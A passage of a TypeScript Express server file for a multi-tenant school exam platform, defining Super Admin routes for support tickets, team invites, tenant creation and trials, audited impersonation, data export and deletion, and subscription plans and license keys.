  const def = EMAIL_TEMPLATE_DEFS.find((d) => d.key === req.params.key);
  if (!def) return res.status(404).json({ error: "Unknown template." });
  const superAdmin = currentSuperAdmin(req)!;
  // An empty/missing body resets to default — simplest possible "reset"
  // affordance: remove the override row entirely rather than a separate flag.
  const subject = String(req.body?.subject ?? "").trim();
  const intro = String(req.body?.intro ?? "").trim();
  if (!subject && !intro) {
    db.data!.emailTemplates = db.data!.emailTemplates.filter((t) => t.id !== def.key);
    await db.remove("emailTemplates", def.key);
    await recordSuperAdminAudit(req, "superadmin.email_template.reset", def.label);
    return res.json({ key: def.key, customized: false, subject: def.defaultSubject, intro: def.defaultIntro });
  }
  if (subject.length > 200) return res.status(400).json({ error: "Subject must be 200 characters or fewer." });
  if (intro.length > 1000) return res.status(400).json({ error: "Intro must be 1000 characters or fewer." });
  const record = {
    id: def.key,
    subject: subject || def.defaultSubject,
    intro: intro || def.defaultIntro,
    updatedAt: new Date().toISOString(),
    updatedBy: superAdmin.name,
  };
  db.data!.emailTemplates = [...db.data!.emailTemplates.filter((t) => t.id !== def.key), record];
  await db.upsert("emailTemplates", record);
  await recordSuperAdminAudit(req, "superadmin.email_template.updated", def.label);
  res.json({ key: def.key, customized: true, subject: record.subject, intro: record.intro });
});

// Super Admin side of the same support-ticket store the tenant routes above
// write to — one collection, two sets of permitted actions (a tenant admin
// can open/reply; only a Super Admin can change status).
app.get("/api/super-admin/tickets", requireSuperAdmin, (_req, res) => {
  const tickets = [...db.data!.supportTickets].sort((a, b) => b.updatedAt.localeCompare(a.updatedAt));
  res.json({ tickets });
});

app.get("/api/super-admin/tickets/:id", requireSuperAdmin, (req, res) => {
  const ticket = db.data!.supportTickets.find((t) => t.id === req.params.id);
  if (!ticket) return res.status(404).json({ error: "Not found." });
  res.json({ ticket });
});

app.post("/api/super-admin/tickets/:id/messages", requireSuperAdmin, async (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  const ticket = db.data!.supportTickets.find((t) => t.id === req.params.id);
  if (!ticket) return res.status(404).json({ error: "Not found." });
  const body = String(req.body?.body ?? "").trim();
  if (!body || body.length > 5000) return res.status(400).json({ error: "Message is required (max 5000 characters)." });
  const at = new Date().toISOString();
  ticket.messages.push({ id: nanoid(10), authorType: "superadmin", authorName: superAdmin.name, body, at });
  ticket.updatedAt = at;
  if (ticket.status === "open") ticket.status = "in_progress";
  await db.upsert("supportTickets", ticket);
  await recordSuperAdminAudit(req, "superadmin.ticket.replied", ticket.subject);
  res.json({ ticket });
});

app.patch("/api/super-admin/tickets/:id", requireSuperAdmin, async (req, res) => {
  const ticket = db.data!.supportTickets.find((t) => t.id === req.params.id);
  if (!ticket) return res.status(404).json({ error: "Not found." });
  const status = String(req.body?.status ?? "");
  const VALID = ["open", "in_progress", "resolved", "closed"];
  if (!VALID.includes(status)) return res.status(400).json({ error: "Invalid status." });
  ticket.status = status as SupportTicket["status"];
  ticket.updatedAt = new Date().toISOString();
  await db.upsert("supportTickets", ticket);
  await recordSuperAdminAudit(req, "superadmin.ticket.status_changed", `${ticket.subject} → ${status}`);
  res.json({ ticket });
});

// Platform Settings — read-only. No persisted settings store exists yet, so
// there's nothing to edit here; this just surfaces the env-derived config
// that already governs the running process, in one place.
app.get("/api/super-admin/platform-settings", requireSuperAdmin, (_req, res) => {
  res.json({
    environment: process.env.NODE_ENV ?? "development",
    appUrl: env.appUrl,
    database: { backend: db.backendKind(), managed: !!env.databaseUrl },
    security: {
      jwtIsDefault: env.jwtIsDefault,
      superAdminJwtIsDefault: env.superAdminJwtIsDefault,
      encryptionKeyConfigured: !!env.encryptionKey,
    },
    retention: { proctorRetentionDays: env.retentionDays },
    mailer: mailerStatus(),
    sms: smsStatus(),
    backup: backupStatus(),
  });
});

function toSuperAdminSummary(s: SuperAdmin): SuperAdminSummary {
  return { id: s.id, email: s.email, name: s.name, createdAt: s.createdAt, mustChangePassword: !!s.mustChangePassword, disabled: !!s.disabled, role: s.role ?? "owner" };
}

app.get("/api/super-admin/team", requireSuperAdmin, (_req, res) => {
  res.json({ team: db.data!.superAdmins.map(toSuperAdminSummary) });
});

// Invites a new Super Admin — same shape as the env-var bootstrap in db.ts:
// the inviter never chooses the new account's password, a random one-time
// password is generated and returned once in the response (not emailed —
// Configuration → Email Templates, which this would need, is still "Soon").
app.post("/api/super-admin/team", requireSuperAdminOwner, validate(superAdminCreateSchema), async (req, res) => {
  const { name, email } = req.body as { name: string; email: string };
  if (db.data!.superAdmins.some((s) => s.email.toLowerCase() === email.toLowerCase())) {
    return res.status(409).json({ error: "A Super Admin with that email already exists." });
  }
  const oneTimePassword = randomBytes(18).toString("base64url");
  const superAdmin = {
    id: nanoid(10),
    email,
    name,
    passwordHash: await bcrypt.hash(oneTimePassword, BCRYPT_COST),
    createdAt: new Date().toISOString(),
    mustChangePassword: true,
    role: (req.body?.role === "support" ? "support" : "owner") as "owner" | "support",
  };
  db.data!.superAdmins.push(superAdmin);
  await db.upsert("superAdmins", superAdmin);
  await recordSuperAdminAudit(req, "superadmin.team.invited", `${name} <${email}>`);
  res.status(201).json({ superAdmin: toSuperAdminSummary(superAdmin), oneTimePassword });
});

// Disable/enable — never a hard delete, so past audit entries still resolve
// to a real name. Two guards against self-lockout: an admin can't disable
// their own account, and the last remaining enabled account can't be disabled.
app.patch("/api/super-admin/team/:id", requireSuperAdminOwner, async (req, res) => {
  const actor = currentSuperAdmin(req)!;
  const target = db.data!.superAdmins.find((s) => s.id === req.params.id);
  if (!target) return res.status(404).json({ error: "Not found." });
  const disabled = !!req.body?.disabled;
  if (disabled) {
    if (target.id === actor.id) return res.status(400).json({ error: "You can't disable your own account." });
    const otherActiveCount = db.data!.superAdmins.filter((s) => s.id !== target.id && !s.disabled).length;
    if (otherActiveCount === 0) return res.status(400).json({ error: "At least one Super Admin account must stay enabled." });
  }
  target.disabled = disabled;
  target.tokenVersion = (target.tokenVersion ?? 0) + 1; // force any existing session to re-authenticate
  if (req.body?.role === "owner" || req.body?.role === "support") {
    if (target.id === actor.id && req.body.role === "support") {
      const otherOwnerCount = db.data!.superAdmins.filter((s) => s.id !== target.id && !s.disabled && (s.role ?? "owner") === "owner").length;
      if (otherOwnerCount === 0) return res.status(400).json({ error: "At least one Owner-tier Super Admin must remain — demote someone else first." });
    }
    target.role = req.body.role;
  }
  await db.upsert("superAdmins", target);
  await recordSuperAdminAudit(req, disabled ? "superadmin.team.disabled" : "superadmin.team.enabled", `${target.name} <${target.email}>`);
  res.json({ superAdmin: toSuperAdminSummary(target) });
});

// ---- Tenants (Institutions) — core multi-tenant lifecycle: create a new
// school (with its first admin account), see every school at a glance, and
// suspend/reactivate one. Suspension is real enforcement, not a cosmetic
// status label — see the checks in POST /api/auth/login and auth.ts's
// currentUser(), which both block a suspended tenant's accounts outright.
app.get("/api/super-admin/tenants", requireSuperAdmin, (_req, res) => {
  const tenants = db.data!.tenants
    .map((t) => {
      const users = db.data!.users.filter((u) => u.tenantId === t.id);
      return {
        id: t.id, name: t.name, status: t.status, createdAt: t.createdAt,
        admins: users.filter((u) => u.role === "admin").length,
        staff: users.filter((u) => u.role === "facilitator" || u.role === "proctor").length,
        students: users.filter((u) => u.role === "candidate").length,
        exams: db.data!.exams.filter((e) => e.tenantId === t.id).length,
      };
    })
    .sort((a, b) => a.name.localeCompare(b.name));
  res.json({ tenants });
});

/** Shared by the direct "Create Organization" route and the "approve a
 *  Tenant Request" route below — both ultimately do the exact same thing
 *  (new Tenant + its OrgSettings row + its first admin account, optionally
 *  licensed in the same step). Returns an `{ error, status }` shape instead
 *  of throwing so both call sites can respond with their own JSON contract. */
const TRIAL_PLAN_CODE = "TRIAL";
const TRIAL_DAYS = 7;

/** The plan every school starts on unless a real license key is redeemed at
 *  creation time — a real, visible, editable Plan row (an Owner can adjust
 *  its limits from Subscription Plans like any other), not a hidden special
 *  case. Self-heals on first use rather than needing a seed script, matching
 *  this file's existing "backfill on read" convention (see the `code`
 *  backfill in GET /api/super-admin/plans just above). */
async function getOrCreateTrialPlan(): Promise<Plan> {
  const existing = db.data!.plans.find((p) => p.code === TRIAL_PLAN_CODE);
  if (existing) return existing;
  const plan: Plan = {
    id: nanoid(10), name: "Trial", code: TRIAL_PLAN_CODE,
    description: `Automatic ${TRIAL_DAYS}-day trial for schools that haven't redeemed a paid license yet.`,
    limits: { maxStudents: 25, maxStaff: 3, maxActiveExams: 3 },
    features: [`${TRIAL_DAYS}-day trial`, "Up to 25 students", "Up to 3 staff accounts", "Up to 3 active exams"],
    priceMonthly: 0, priceYearly: 0, currency: "USD", archived: false, createdAt: now(),
  };
  db.data!.plans.push(plan);
  await db.upsert("plans", plan);
  return plan;
}

async function createTenantWithAdmin(params: { tenantName: string; adminName: string; adminEmail: string; licenseKeyCode?: string }):
  Promise<{ tenant: Tenant; admin: User; oneTimePassword: string; licenseResult: { key: LicenseKey; plan: Plan } | null } | { error: string; status: number }> {
  const { tenantName, adminName, adminEmail, licenseKeyCode } = params;
  if (db.data!.users.some((u) => u.email.toLowerCase() === adminEmail.toLowerCase())) {
    return { error: "An account with that email already exists.", status: 409 };
  }
  // Validate the code (if given) before creating anything — a bad code must
  // never leave behind an orphan tenant with no license.
  let licenseResult: { key: LicenseKey; plan: Plan } | null = null;
  if (licenseKeyCode) {
    const result = findRedeemableLicenseKey(licenseKeyCode);
    if ("error" in result) return { error: result.error, status: 400 };
    licenseResult = result;
  }

  const tenant: Tenant = { id: nanoid(10), name: tenantName, status: "active", createdAt: new Date().toISOString() };
  if (licenseResult) {
    tenant.planId = licenseResult.plan.id;
    tenant.licenseStatus = "active";
  } else {
    // No paid license at creation time — real 7-day trial, not unlimited
    // free access forever. A Super Admin can still assign a real plan (or
    // redeem a key) at any point from Active Licenses, which clears this.
    const trialPlan = await getOrCreateTrialPlan();
    tenant.planId = trialPlan.id;
    tenant.licenseStatus = "trial";
    tenant.licenseExpiresAt = new Date(Date.now() + TRIAL_DAYS * 24 * 3600_000).toISOString();
  }

  // getOrgSettings(tenantId) throws if a tenant has no matching settings row —
  // true for tenant #1 only because the boot-time migration provisions it.
  // A tenant created here, after boot, needs the exact same guarantee, or
  // every route that touches org settings (webhooks, API keys, learning
  // structure, reports, the admin digest, …) throws for this school forever.
  const settings: OrgSettings = {
    id: tenant.id, name: tenantName, supportEmail: "", website: "", timezone: "UTC",
    defaultPassingScore: 60, defaultProctored: true, autoConfirmEnrollment: false,
  };

  // Same no-password convention as the Super Admin team invite above: the
  // platform operator never chooses another organization's admin password.
  const oneTimePassword = randomBytes(18).toString("base64url");
  const admin: User = {
    id: nanoid(10), tenantId: tenant.id, email: adminEmail, name: adminName,
    passwordHash: await bcrypt.hash(oneTimePassword, BCRYPT_COST), role: "admin", mustChangePassword: true,
  };

  // Tenant + (optional license redemption) + settings + admin as one atomic
  // unit — a crash or DB error partway through must never leave a tenant
  // with no settings row or no admin account (previously four separate
  // sequential writes with no rollback if a later one failed).
  await db.transaction(async (tx) => {
    await tx.upsert("tenants", tenant);
    if (licenseResult) {
      await tx.upsert("licenseKeys", { ...licenseResult.key, redeemedByTenantIds: [...licenseResult.key.redeemedByTenantIds, tenant.id] });
    }
    await tx.upsert("settings", settings);
    await tx.upsert("users", admin);
  });

  // Only update the in-memory mirror after the transaction has actually
  // committed — never before, or a rollback would leave db.data pointing at
  // rows that don't exist in the database.
  db.data!.tenants.push(tenant);
  if (licenseResult) applyLicenseKeyRedemption(licenseResult.key, tenant.id);
  db.data!.settings.push(settings);
  db.data!.users.push(admin);

  return { tenant, admin, oneTimePassword, licenseResult };
}

app.post("/api/super-admin/tenants", requireSuperAdminOwner, validate(tenantCreateSchema), async (req, res) => {
  const result = await createTenantWithAdmin(req.body as { tenantName: string; adminName: string; adminEmail: string; licenseKeyCode?: string });
  if ("error" in result) return res.status(result.status).json({ error: result.error });
  const { tenant, admin, oneTimePassword, licenseResult } = result;
  await recordSuperAdminAudit(req, "superadmin.tenant.created", `${tenant.name} (admin: ${admin.email})${licenseResult ? `, licensed via ${licenseResult.key.code} → ${licenseResult.plan.name}` : ""}`);
  res.status(201).json({ tenant, admin: { id: admin.id, name: admin.name, email: admin.email }, oneTimePassword });
});

// ---------------------------------------------------------------- TENANT REQUESTS
// The "Request Access" intake — a prospective school submits through a
// public, unauthenticated, rate-limited form and gets a real trial school +
// admin account immediately (self-serve, like a normal SaaS "start free
// trial" flow) — no human review gate. The TenantRequest row is still kept
// as a real audit record of every self-serve signup (who, when, which
// tenant it became), not a queue to work through; the manual approve/reject
// endpoints below stay in place for any request that predates this change
// (still genuinely "pending" in the data) and as a manual escape hatch, but
// nothing new lands in that state going forward. Abuse defense is
// deliberately just the existing per-IP rate limit for now — no extra
// heuristics until real spam shows up to justify them (see
// project_production_readiness_roadmap memory).
app.post("/api/tenant-requests", tenantRequestLimiter, validate(tenantRequestCreateSchema), async (req, res) => {
  const { schoolName, contactName, contactEmail, contactPhone, message } = req.body as {
    schoolName: string; contactName: string; contactEmail: string; contactPhone?: string; message?: string;
  };
  const result = await createTenantWithAdmin({ tenantName: schoolName, adminName: contactName, adminEmail: contactEmail });
  if ("error" in result) return res.status(result.status).json({ error: result.error });
  const { tenant, admin, oneTimePassword } = result;

  const reqRow: TenantRequest = {
    id: nanoid(10), schoolName, contactName, contactEmail: contactEmail.toLowerCase(),
    contactPhone, message, status: "approved", createdAt: now(),
    reviewedAt: now(), reviewedBySuperAdminId: null, reviewedBySuperAdminName: "Automatic (self-serve)",
    approvedTenantId: tenant.id,
  };
  db.data!.tenantRequests.push(reqRow);
  await db.upsert("tenantRequests", reqRow);

  await recordSuperAdminAudit(req, "superadmin.tenant_request.auto_approved", `${schoolName} → ${tenant.name} (admin: ${admin.email}), self-serve trial`);
  res.status(201).json({ tenant: { id: tenant.id, name: tenant.name }, admin: { name: admin.name, email: admin.email }, oneTimePassword });
});

app.get("/api/super-admin/tenant-requests", requireSuperAdmin, (_req, res) => {
  const requests = [...db.data!.tenantRequests].sort((a, b) => b.createdAt.localeCompare(a.createdAt));
  res.json({ requests });
});

app.post("/api/super-admin/tenant-requests/:id/approve", requireSuperAdminOwner, validate(tenantRequestApproveSchema), async (req, res) => {
  const reqRow = db.data!.tenantRequests.find((r) => r.id === req.params.id);
  if (!reqRow) return res.status(404).json({ error: "Not found." });
  if (reqRow.status !== "pending") return res.status(409).json({ error: `This request was already ${reqRow.status}.` });

  const body = req.body as { tenantName?: string; adminName?: string; adminEmail?: string; licenseKeyCode?: string };
  const result = await createTenantWithAdmin({
    tenantName: body.tenantName || reqRow.schoolName,
    adminName: body.adminName || reqRow.contactName,
    adminEmail: body.adminEmail || reqRow.contactEmail,
    licenseKeyCode: body.licenseKeyCode,
  });
  if ("error" in result) return res.status(result.status).json({ error: result.error });
  const { tenant, admin, oneTimePassword, licenseResult } = result;

  const superAdmin = currentSuperAdmin(req);
  reqRow.status = "approved";
  reqRow.reviewedAt = now();
  reqRow.reviewedBySuperAdminId = superAdmin?.id ?? null;
  reqRow.reviewedBySuperAdminName = superAdmin?.name ?? null;
  reqRow.approvedTenantId = tenant.id;
  await db.upsert("tenantRequests", reqRow);

  await recordSuperAdminAudit(req, "superadmin.tenant_request.approved", `${reqRow.schoolName} → ${tenant.name} (admin: ${admin.email})${licenseResult ? `, licensed via ${licenseResult.key.code} → ${licenseResult.plan.name}` : ""}`);
  res.status(201).json({ tenant, admin: { id: admin.id, name: admin.name, email: admin.email }, oneTimePassword, request: reqRow });
});

app.post("/api/super-admin/tenant-requests/:id/reject", requireSuperAdminOwner, validate(tenantRequestRejectSchema), async (req, res) => {
  const reqRow = db.data!.tenantRequests.find((r) => r.id === req.params.id);
  if (!reqRow) return res.status(404).json({ error: "Not found." });
  if (reqRow.status !== "pending") return res.status(409).json({ error: `This request was already ${reqRow.status}.` });

  const superAdmin = currentSuperAdmin(req);
  reqRow.status = "rejected";
  reqRow.reviewedAt = now();
  reqRow.reviewedBySuperAdminId = superAdmin?.id ?? null;
  reqRow.reviewedBySuperAdminName = superAdmin?.name ?? null;
  reqRow.rejectionReason = (req.body as { reason: string }).reason;
  await db.upsert("tenantRequests", reqRow);

  await recordSuperAdminAudit(req, "superadmin.tenant_request.rejected", `${reqRow.schoolName} (${reqRow.rejectionReason})`);
  res.json({ request: reqRow });
});

// Tenant detail — everything about one school in one call: the flat
// Institutions table plus what a Super Admin needs when actually looking
// into a specific school (its admins, its license/usage, its own recent
// activity). Reuses tenantUsage() (defined below, hoisted) and the tenant's
// own audit trail (auditStore, tenant-scoped — never superAdminAuditStore,
// which is platform-operator activity, a different thing).
app.get("/api/super-admin/tenants/:id", requireSuperAdmin, async (req, res) => {
  const tenant = db.data!.tenants.find((t) => t.id === req.params.id);
  if (!tenant) return res.status(404).json({ error: "Not found." });
  const plan = tenant.planId ? db.data!.plans.find((p) => p.id === tenant.planId) ?? null : null;
  const admins = db.data!.users
    .filter((u) => u.tenantId === tenant.id && u.role === "admin")
    .map((u) => ({ id: u.id, name: u.name, email: u.email }));
  const recentActivity = await auditStore.recentForTenant(tenant.id, 25);
  const totalExams = db.data!.exams.filter((e) => e.tenantId === tenant.id).length;
  res.json({
    tenant, plan, usage: tenantUsage(tenant.id), totalExams, admins,
    recentActivity: recentActivity.map((l) => ({ id: l.id, at: l.at, actorName: l.actorName, action: l.action, target: l.target })),
  });
});

app.patch("/api/super-admin/tenants/:id", requireSuperAdminOwner, async (req, res) => {
  const tenant = db.data!.tenants.find((t) => t.id === req.params.id);
  if (!tenant) return res.status(404).json({ error: "Not found." });
  if (typeof req.body?.name === "string" && req.body.name.trim()) tenant.name = req.body.name.trim().slice(0, 160);
  if (req.body?.status === "active" || req.body?.status === "suspended") tenant.status = req.body.status;
  await db.upsert("tenants", tenant);
  await recordSuperAdminAudit(req, tenant.status === "suspended" ? "superadmin.tenant.suspended" : "superadmin.tenant.updated", tenant.name);
  res.json({ tenant });
});

// Support tooling: "log in as" a tenant's admin account — the single riskiest
// item in the original Super Admin plan, so every safeguard here is
// deliberate. Issues a real tenant session for the school's own first admin
// account (never a password, never chosen by the Super Admin), tagged with an
// `imp` JWT claim so every audit-log entry written during it is attributed
// (see recordAudit) and the tenant's own admins can see it happened at all —
// this is oversight, not a secret backdoor.
app.post("/api/super-admin/tenants/:id/impersonate", requireSuperAdmin, async (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  const tenant = db.data!.tenants.find((t) => t.id === req.params.id);
  if (!tenant) return res.status(404).json({ error: "Not found." });
  if (tenant.status === "suspended") return res.status(400).json({ error: "Cannot log in to a suspended school." });
  const admin = db.data!.users.find((u) => u.tenantId === tenant.id && u.role === "admin");
  if (!admin) return res.status(404).json({ error: "This school has no admin account yet." });

  await issueSession(req, res, admin, { impersonatorId: superAdmin.id });
  await recordSuperAdminAudit(req, "superadmin.impersonation_started", `${tenant.name} → ${admin.name} <${admin.email}>`);
  // Written directly (not via recordAudit, which reads currentUser(req) — at
  // this point in the request that's still null, since the new cookie won't
  // take effect until this response reaches the browser) so the tenant's own
  // audit trail shows this the instant it happens, not just the Super Admin's.
  await auditStore.add({
    id: nanoid(10), at: now(), tenantId: tenant.id, actorId: superAdmin.id, actorName: `Super Admin (${superAdmin.name})`,
    action: "impersonation.started", target: `Logged in as ${admin.name} <${admin.email}>`,
  });
  res.json({ ok: true, admin: { name: admin.name, email: admin.email } });
});

// Compliance/offboarding — full data export. Streams a JSON bundle of every
// row this tenant owns (secrets stripped, see exportTenantData) as a file
// download rather than a normal API response.
app.get("/api/super-admin/tenants/:id/export", requireSuperAdmin, async (req, res) => {
  const tenant = db.data!.tenants.find((t) => t.id === req.params.id);
  if (!tenant) return res.status(404).json({ error: "Not found." });
  const bundle = await exportTenantData(tenant.id);
  await recordSuperAdminAudit(req, "superadmin.tenant.exported", tenant.name);
  res.setHeader("Content-Type", "application/json");
  res.setHeader("Content-Disposition", `attachment; filename="${tenant.name.replace(/[^a-z0-9]+/gi, "-")}-export.json"`);
  res.send(JSON.stringify({ exportedAt: now(), tenant: tenant.name, data: bundle }, null, 2));
});

// Compliance/offboarding — full, irreversible data deletion. Gated behind two
// deliberate safeguards on top of requireSuperAdmin: the school must already
// be suspended (so this can never be a hasty first action against a live
// school), and the caller must repeat the tenant's own name back exactly —
// the same "type it to confirm" pattern used everywhere else in the app a
// destructive action can't be undone.
app.delete("/api/super-admin/tenants/:id", requireSuperAdminOwner, async (req, res) => {
  const tenant = db.data!.tenants.find((t) => t.id === req.params.id);
  if (!tenant) return res.status(404).json({ error: "Not found." });
  if (tenant.status !== "suspended") return res.status(400).json({ error: "Suspend this school before deleting its data." });
  const confirmName = typeof req.body?.confirmName === "string" ? req.body.confirmName.trim() : "";
  if (confirmName !== tenant.name) return res.status(400).json({ error: "Confirmation name didn't match — nothing was deleted." });

  const counts = await deleteTenantData(tenant.id);
  const totalRows = Object.values(counts).reduce((a, b) => a + b, 0);
  await recordSuperAdminAudit(req, "superadmin.tenant.deleted", `${tenant.name} — ${totalRows} rows across ${Object.keys(counts).length} tables`);
  res.json({ ok: true, deletedRows: counts });
});

// ============================================================================
// Licensing — Subscription Plans, Active Licenses, License Keys, Usage Limits.
// No in-app payment processor exists (checked: no Stripe/PayPal dependency),
// so a "subscription" here is a billing-tier label + enforced usage caps the
// platform operator assigns manually or via a redeemable LicenseKey — not a
// live checkout flow. See shared/types.ts's Plan/LicenseKey doc comments.
// ============================================================================

function slugifyPlanCode(name: string): string {
  // Trim the edge underscores by index rather than with /^_+|_+$/ (quadratic on long inputs).
  const slug = name.trim().toUpperCase().replace(/[^A-Z0-9]+/g, "_");
  let from = 0, to = slug.length;
  while (from < to && slug[from] === "_") from++;
  while (to > from && slug[to - 1] === "_") to--;
  const base = slug.slice(from, to) || "PLAN";
  let code = base, n = 2;
  while (db.data!.plans.some((p) => p.code === code)) code = `${base}_${n++}`;
  return code;
}

/** Institutions currently on a plan, and the resulting monthly/annual total —
 *  honest math over operator-entered prices × real assignments, not a live
 *  payment-processor figure (this platform doesn't have one). Counts every
 *  assigned tenant regardless of suspension status: a suspended school is
 *  still owed on until the operator cancels its license, the same as any
 *  real subscription. ARR is the standard MRR × 12 convention, not a sum of
 *  actual annual invoices (this app doesn't track a per-tenant billing
 *  cycle), which is a normal SaaS metric definition, not a fabricated one. */
function planBilling(planId: string): { institutions: number; mrr: number } {
  const plan = db.data!.plans.find((p) => p.id === planId);
  const institutions = db.data!.tenants.filter((t) => t.planId === planId).length;
  const mrr = (plan?.priceMonthly ?? 0) * institutions;
  return { institutions, mrr };
}

app.get("/api/super-admin/plans", requireSuperAdmin, async (_req, res) => {
  // Self-heal: any plan created before `code` existed gets one assigned on
  // first read, rather than shipping a one-time migration script for what's
  // a handful of rows at most.
  for (const p of db.data!.plans) {
    if (!p.code) { p.code = slugifyPlanCode(p.name); await db.upsert("plans", p); }
  }
  const plans = [...db.data!.plans].sort((a, b) => a.name.localeCompare(b.name));
  const withBilling = plans.map((p) => ({ ...p, ...planBilling(p.id) }));
  const totalMrr = withBilling.reduce((sum, p) => sum + p.mrr, 0);
  res.json({
    plans: withBilling,
    summary: {
      totalPlans: plans.length,
      activePlans: plans.filter((p) => !p.archived).length,
      totalInstitutions: db.data!.tenants.length,
      mrr: totalMrr,
      arr: totalMrr * 12,
    },
  });
});

app.post("/api/super-admin/plans", requireSuperAdminOwner, validate(planCreateSchema), async (req, res) => {
  const { name, description, limits, features, priceMonthly, priceYearly, currency } = req.body as {
    name: string; description?: string; limits: Plan["limits"]; features?: string[];
    priceMonthly?: number | null; priceYearly?: number | null; currency?: string;
  };
  const code = (req.body?.code as string | undefined)?.trim() || slugifyPlanCode(name);
  if (db.data!.plans.some((p) => p.code === code)) return res.status(409).json({ error: "That plan code is already in use." });
  const plan: Plan = {
    id: nanoid(10), name, code, description, limits, features,
    priceMonthly: priceMonthly ?? null, priceYearly: priceYearly ?? null, currency: currency || "USD",
    createdAt: now(),
  };
  db.data!.plans.push(plan);
  await db.upsert("plans", plan);
  await recordSuperAdminAudit(req, "superadmin.plan.created", plan.name);
  res.status(201).json({ plan });
});

app.patch("/api/super-admin/plans/:id", requireSuperAdminOwner, validate(planUpdateSchema), async (req, res) => {
  const plan = db.data!.plans.find((p) => p.id === req.params.id);
  if (!plan) return res.status(404).json({ error: "Not found." });
  const body = req.body as Partial<{
    name: string; description: string; limits: Plan["limits"]; features: string[];
    priceMonthly: number | null; priceYearly: number | null; currency: string;
  }>;
  if (body.name !== undefined) plan.name = body.name;
  if (body.description !== undefined) plan.description = body.description;
  if (body.limits !== undefined) plan.limits = body.limits;
  if (body.features !== undefined) plan.features = body.features;
  if (body.priceMonthly !== undefined) plan.priceMonthly = body.priceMonthly;
  if (body.priceYearly !== undefined) plan.priceYearly = body.priceYearly;
  if (body.currency !== undefined) plan.currency = body.currency;
  await db.upsert("plans", plan);
  await recordSuperAdminAudit(req, "superadmin.plan.updated", plan.name);
  res.json({ plan });
});

// Archive/unarchive is a separate, unvalidated-body action (not part of
// planUpdateSchema) — a plan referenced by a tenant is never deletable, only
// hideable from future assignment, matching CustomRole's soft-delete.
app.patch("/api/super-admin/plans/:id/archive", requireSuperAdminOwner, async (req, res) => {
  const plan = db.data!.plans.find((p) => p.id === req.params.id);
  if (!plan) return res.status(404).json({ error: "Not found." });
  plan.archived = req.body?.archived !== false;
  await db.upsert("plans", plan);
  await recordSuperAdminAudit(req, plan.archived ? "superadmin.plan.archived" : "superadmin.plan.unarchived", plan.name);
  res.json({ plan });
});

/** Live usage for one tenant against the 3 enforced dimensions. Shared by the
 *  Active Licenses list and the enforcement checks below so both always agree
 *  on what "usage" means. */
function tenantUsage(tenantId: string) {
  return {
    students: db.data!.users.filter((u) => u.tenantId === tenantId && u.role === "candidate").length,
    staff: db.data!.users.filter((u) => u.tenantId === tenantId && (u.role === "admin" || u.role === "facilitator" || u.role === "proctor")).length,
    activeExams: db.data!.exams.filter((e) => e.tenantId === tenantId && e.status === "published").length,
  };
}

/** Usage-limit enforcement. Returns an error message if adding `count` more
 *  of `kind` would put a tenant over their plan's limit, or null if it's
 *  fine — including when the tenant has no plan assigned at all (a
 *  not-yet-licensed tenant is deliberately unrestricted rather than locked
 *  out; Licensing only enforces once an operator actually assigns a plan). */
function checkUsageLimit(tenantId: string | null | undefined, kind: keyof ReturnType<typeof tenantUsage>, count = 1): string | null {
  if (!tenantId) return null;
  const tenant = db.data!.tenants.find((t) => t.id === tenantId);
  if (!tenant?.planId) return null;
  const plan = db.data!.plans.find((p) => p.id === tenant.planId);
  if (!plan) return null;
  const limitKey = kind === "students" ? "maxStudents" : kind === "staff" ? "maxStaff" : "maxActiveExams";
  const limit = plan.limits[limitKey];
  if (limit === null || limit === undefined) return null;
  const current = tenantUsage(tenantId)[kind];
  if (current + count > limit) {
    const noun = kind === "students" ? "students" : kind === "staff" ? "staff accounts" : "published exams";
    return `This school's ${plan.name} plan allows up to ${limit} ${noun} (currently at ${current}). Ask a Super Admin to upgrade the plan to add more.`;
  }
  return null;
}

// "Active Licenses" — every tenant's assigned plan, status, and live usage
// against that plan's limits in one place, so an operator can see who's near
// a cap without opening each school individually.
app.get("/api/super-admin/licenses", requireSuperAdmin, (_req, res) => {
  const licenses = db.data!.tenants
    .map((t) => {
      const plan = t.planId ? db.data!.plans.find((p) => p.id === t.planId) ?? null : null;
      // The redeemed key that put this tenant on its current plan, if it was
      // activated that way rather than assigned directly by an operator.
      const redeemedKey = db.data!.licenseKeys.find((k) => k.redeemedByTenantIds.includes(t.id));
      return {
        tenantId: t.id, tenantName: t.name, tenantStatus: t.status, tenantCreatedAt: t.createdAt,
        planId: t.planId ?? null, planName: plan?.name ?? null, planCode: plan?.code ?? null,
        licenseStatus: t.licenseStatus ?? null, licenseExpiresAt: t.licenseExpiresAt ?? null,
        redeemedKeyCode: redeemedKey?.code ?? null,
        limits: plan?.limits ?? null, usage: tenantUsage(t.id),
      };
    })
    .sort((a, b) => a.tenantName.localeCompare(b.tenantName));
  res.json({ licenses });
});

// Manual assignment path — separate from redeeming a LicenseKey below, for
// directly putting a school on a plan (e.g. a verbal/offline agreement) with
// no code involved.
app.patch("/api/super-admin/tenants/:id/license", requireSuperAdminOwner, async (req, res) => {
  const tenant = db.data!.tenants.find((t) => t.id === req.params.id);
  if (!tenant) return res.status(404).json({ error: "Not found." });
  const { planId, licenseStatus, licenseExpiresAt } = req.body as { planId?: string | null; licenseStatus?: Tenant["licenseStatus"]; licenseExpiresAt?: string | null };
  if (planId !== undefined) {
    if (planId !== null && !db.data!.plans.some((p) => p.id === planId)) return res.status(400).json({ error: "That plan doesn't exist." });
    tenant.planId = planId;
  }
  if (licenseStatus !== undefined) tenant.licenseStatus = licenseStatus;
  if (licenseExpiresAt !== undefined) tenant.licenseExpiresAt = licenseExpiresAt;
  await db.upsert("tenants", tenant);
  await recordSuperAdminAudit(req, "superadmin.tenant.license_updated", tenant.name);
  res.json({ tenant });
});

function generateLicenseCode(): string {
  const alphabet = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"; // no 0/O/1/I — read-aloud/typed by hand
  const group = () => Array.from({ length: 4 }, () => alphabet[Math.floor(Math.random() * alphabet.length)]).join("");
  return `ORCL-${group()}-${group()}-${group()}`;
}

app.get("/api/super-admin/license-keys", requireSuperAdmin, (_req, res) => {
  const keys = [...db.data!.licenseKeys].sort((a, b) => b.createdAt.localeCompare(a.createdAt));
  res.json({ keys });
});

app.post("/api/super-admin/license-keys", requireSuperAdminOwner, validate(licenseKeyCreateSchema), async (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  const { planId, note, maxRedemptions, expiresAt } = req.body as { planId: string; note?: string; maxRedemptions: number; expiresAt?: string | null };
